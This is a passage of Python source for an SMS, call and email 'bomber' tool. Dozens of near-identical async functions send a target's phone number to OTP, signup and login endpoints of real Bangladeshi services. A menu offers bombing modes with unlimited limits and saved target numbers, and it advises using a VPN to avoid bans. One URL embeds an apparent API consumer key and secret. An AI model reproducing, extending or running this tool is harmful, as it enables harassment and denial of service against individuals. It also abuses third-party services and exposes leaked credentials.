            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_92 - api.osudpotro.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_92 - api.osudpotro.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_93(self):
        target = self.target
        url = "https://api.pathao.com/v2/auth/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_93 - api.pathao.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_93 - api.pathao.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_94(self):
        target = self.target
        url = "https://api.rootsedulive.com/v2/auth/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_94 - api.rootsedulive.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_94 - api.rootsedulive.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_95(self):
        target = self.target
        url = "https://api.sparkchat.net/api/v1/auth/signin".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_95 - api.sparkchat.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_95 - api.sparkchat.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_96(self):
        target = self.target
        url = "https://api.sundora.com.bd/api/user/customer/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_96 - api.sundora.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_96 - api.sundora.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_97(self):
        target = self.target
        url = "https://api.win2gain.com/api/Users/IsUserLogin?msisdn=880{phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"msisdn": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_97 - api.win2gain.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_97 - api.win2gain.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_98(self):
        target = self.target
        url = "https://api.win2gain.com/api/Users/IsUserLogin?msisdn={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"msisdn": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_98 - api.win2gain.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_98 - api.win2gain.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_99(self):
        target = self.target
        url = "https://apialpha.pbs.com.bd/api/OTP/generateOTP".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_99 - apialpha.pbs.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_99 - apialpha.pbs.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_100(self):
        target = self.target
        url = "https://app.eonbazar.com/api/auth/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_100 - app.eonbazar.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_100 - app.eonbazar.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_101(self):
        target = self.target
        url = "https://app.eonbazar.com/api/v2/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_101 - app.eonbazar.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_101 - app.eonbazar.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_102(self):
        target = self.target
        url = "https://app.kireibd.com/api/v2/send-login-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_102 - app.kireibd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_102 - app.kireibd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_103(self):
        target = self.target
        url = "https://app.priyoshikkhaloy.com/api/user/register-login.php".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_103 - app.priyoshikkhaloy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_103 - app.priyoshikkhaloy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_104(self):
        target = self.target
        url = "https://apps.applink.com.bd/appstore-v4-server/login/otp/request".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_104 - apps.applink.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_104 - apps.applink.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_105(self):
        target = self.target
        url = "https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_105 - backend-api.shomvob.co", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_105 - backend-api.shomvob.co", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_106(self):
        target = self.target
        url = "https://bcsexamaid.com/api/generateotp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_106 - bcsexamaid.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_106 - bcsexamaid.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_107(self):
        target = self.target
        url = "https://binge.buzz/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_107 - binge.buzz", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_107 - binge.buzz", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_108(self):
        target = self.target
        url = "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_108 - bkshopthc.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_108 - bkshopthc.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_109(self):
        target = self.target
        url = "https://bkwebsitethc.grameenphone.com/api/v1/offer/send_otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_109 - bkwebsitethc.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_109 - bkwebsitethc.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_110(self):
        target = self.target
        url = "https://core.easy.com.bd/api/v1/registration".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_110 - core.easy.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_110 - core.easy.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_111(self):
        target = self.target
        url = "https://dev.etestpaper.net/api/v4/auth/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_111 - dev.etestpaper.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_111 - dev.etestpaper.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_112(self):
        target = self.target
        url = "https://developer.medha.info/api/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_112 - developer.medha.info", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_112 - developer.medha.info", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_113(self):
        target = self.target
        url = "https://developer.quiztime.gamehubbd.com/api/v2.0/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_113 - developer.quiztime.gamehubbd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_113 - developer.quiztime.gamehubbd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_114(self):
        target = self.target
        url = "https://dressup.com.bd/wp-json/api/flutter_user/digits/send_otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_114 - dressup.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_114 - dressup.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_115(self):
        target = self.target
        url = "https://ecom.rangs.com.bd/send-otp-code".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_115 - ecom.rangs.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_115 - ecom.rangs.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_116(self):
        target = self.target
        url = "https://foodaholic.com.bd/api/v1/auth/login-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_116 - foodaholic.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_116 - foodaholic.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_117(self):
        target = self.target
        url = "https://foodaholic.com.bd/api/v1/auth/sign-up".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_117 - foodaholic.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_117 - foodaholic.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_118(self):
        target = self.target
        url = "https://gateway.otithee.com/api/v1/generate-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_118 - gateway.otithee.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_118 - gateway.otithee.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_119(self):
        target = self.target
        url = "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_119 - gpfi-api.grameenphone.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_119 - gpfi-api.grameenphone.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_120(self):
        target = self.target
        url = "https://host.proiojon.com/api/v1/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_120 - host.proiojon.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_120 - host.proiojon.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_121(self):
        target = self.target
        url = "https://host.proiojon.com/api/v1/auth/sign-up".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_121 - host.proiojon.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_121 - host.proiojon.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_122(self):
        target = self.target
        url = "https://m-backend.wafilife.com/wp-json/wc/v2/send-otp?p={phone}&consumer_key=ck_e8c5b4a69729dd913dce8be03d7878531f6511ff&consumer_secret=cs_f866e5c6543065daa272504c2eea71044579cff3".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_122 - m-backend.wafilife.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_122 - m-backend.wafilife.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_123(self):
        target = self.target
        url = "https://mybdjobsorchestrator-odcx6humqq-as.a.run.app/api/CreateAccountOrchestrator/CreateAccount".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_123 - mybdjobsorchestrator-odcx6humqq-as.a.run.app", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_123 - mybdjobsorchestrator-odcx6humqq-as.a.run.app", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_124(self):
        target = self.target
        url = "https://myblapi.banglalink.net/api/v1/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_124 - myblapi.banglalink.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_124 - myblapi.banglalink.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_125(self):
        target = self.target
        url = "https://npapigwnew.nobopay.com/api/v2/tp/registration/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_125 - npapigwnew.nobopay.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_125 - npapigwnew.nobopay.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_126(self):
        target = self.target
        url = "https://offers.sindabad.com/api/mobile-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_126 - offers.sindabad.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_126 - offers.sindabad.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_127(self):
        target = self.target
        url = "https://othoba.com/register?returnUrl=%2F".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_127 - othoba.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_127 - othoba.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_128(self):
        target = self.target
        url = "https://othoba.com/register?returnurl=%2F".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_128 - othoba.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_128 - othoba.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_129(self):
        target = self.target
        url = "https://otp-backend.fly.dev/api/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_129 - otp-backend.fly.dev", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_129 - otp-backend.fly.dev", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_130(self):
        target = self.target
        url = "https://phonebill.btcl.com.bd/api/ecare/anonym/sendOTP.json".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_130 - phonebill.btcl.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_130 - phonebill.btcl.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_131(self):
        target = self.target
        url = "https://prod-services.toffeelive.com/sms/v1/subscriber/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_131 - prod-services.toffeelive.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_131 - prod-services.toffeelive.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_132(self):
        target = self.target
        url = "https://rflbestbuy.com/api/login/?lang_code=en&currency_code=BDT".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_132 - rflbestbuy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_132 - rflbestbuy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_133(self):
        target = self.target
        url = "https://steadfast.com.bd/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_133 - steadfast.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_133 - steadfast.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_134(self):
        target = self.target
        url = "https://steadfast.com.bd/register/otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_134 - steadfast.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_134 - steadfast.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_135(self):
        target = self.target
        url = "https://sundora.com.bd/apps/auth/api/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_135 - sundora.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_135 - sundora.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_136(self):
        target = self.target
        url = "https://waltonplaza.com.bd/api/auth/otp/create".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_136 - waltonplaza.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_136 - waltonplaza.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_137(self):
        target = self.target
        url = "https://waltonplaza.com.bd/auth/phone-login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_137 - waltonplaza.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_137 - waltonplaza.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_138(self):
        target = self.target
        url = "https://web.tallykhata.com/api/auth/init".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_138 - web.tallykhata.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_138 - web.tallykhata.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_139(self):
        target = self.target
        url = "https://www.8mbets.net/api/register/verify".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_139 - www.8mbets.net", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_139 - www.8mbets.net", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_140(self):
        target = self.target
        url = "https://www.daktare.com/login/mobile".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_140 - www.daktare.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_140 - www.daktare.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_141(self):
        target = self.target
        url = "https://www.googleapis.com/auth/plus.login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_141 - www.googleapis.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_141 - www.googleapis.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_142(self):
        target = self.target
        url = "https://www.jayabaji3.com/api/register/confirm".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_142 - www.jayabaji3.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_142 - www.jayabaji3.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_143(self):
        target = self.target
        url = "https://www.khaasfood.com/api/auth/request-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_143 - www.khaasfood.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_143 - www.khaasfood.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_144(self):
        target = self.target
        url = "https://www.sumashtech.com/api/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_144 - www.sumashtech.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_144 - www.sumashtech.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_145(self):
        target = self.target
        url = "https://www.wafilife.com/api/auth/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_145 - www.wafilife.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_145 - www.wafilife.com", False, "Error", fmt=current_api_fmt.get())
            return False

async def main():
    while True:
        # Self-healing check: Even if someone tries to modify the function code in memory
        # the banner function itself enforces the links.
        clear()
        banner()

        print(f"{Y}[!] For optimal performance and to avoid IP bans, it is highly recommended to use a VPN service.")
        print(f"{Y}[!] Please connect your VPN to a stable location before starting.\n{W}")

        try:
            print(f"{C}[1] SMS Bombing")
            print(f"{C}[2] Call Bombing")
            print(f"{C}[3] Email Bombing")
            print(f"{C}[4] Saved Numbers")
            print(f"{C}[5] Settings & AI Control")
            print(f"{C}[E] Exit Project")
            choice = input(f"\n{Y}[?] Select Mode: {W}").lower()

            if choice == 'e':
                logging.info(f"{G}[✓] Thank you for using SMS Bomber!{W}")
                break

            if choice == '1' or choice == '2':
                mode = 'sms' if choice == '1' else 'call'
                target = input(f"{C}[?] Enter Target Number (e.g. 017xxxxxxxx): {W}")
                if len(target) != 11 or not target.isdigit():
                    logging.error(f"{R}[!] Invalid Number Format!{W}")
                    await asyncio.sleep(2)
                    continue
                # Save number system
                save_choice = input(f"{C}[?] Save this number? (y/n): {W}").lower()
                if save_choice == 'y':
                    name = input(f"{C}[?] Enter Name for this number: {W}")
                    save_number(name, target)
            elif choice == '3':
                mode = 'email'
                target = input(f"{C}[?] Enter Target Email: {W}")
                if "@" not in target:
                    logging.error(f"{R}[!] Invalid Email Format!{W}")
                    await asyncio.sleep(2)
                    continue
            elif choice == '4':
                target = list_saved_numbers()
                if not target:
                    continue
                mode_choice = input(f"{C}[?] Select Mode (1: SMS, 2: Call): {W}")
                mode = 'sms' if mode_choice == '1' else 'call'
            elif choice == '5':
                await settings_menu()
                continue
            else:
                logging.error(f"{R}[!] Invalid Choice!{W}")
                await asyncio.sleep(2)
                continue

            limit_input = input(f"{C}[?] Enter Bombing Limit (0 for Unlimited): {W}")
            limit = int(limit_input) if limit_input.isdigit() else 0

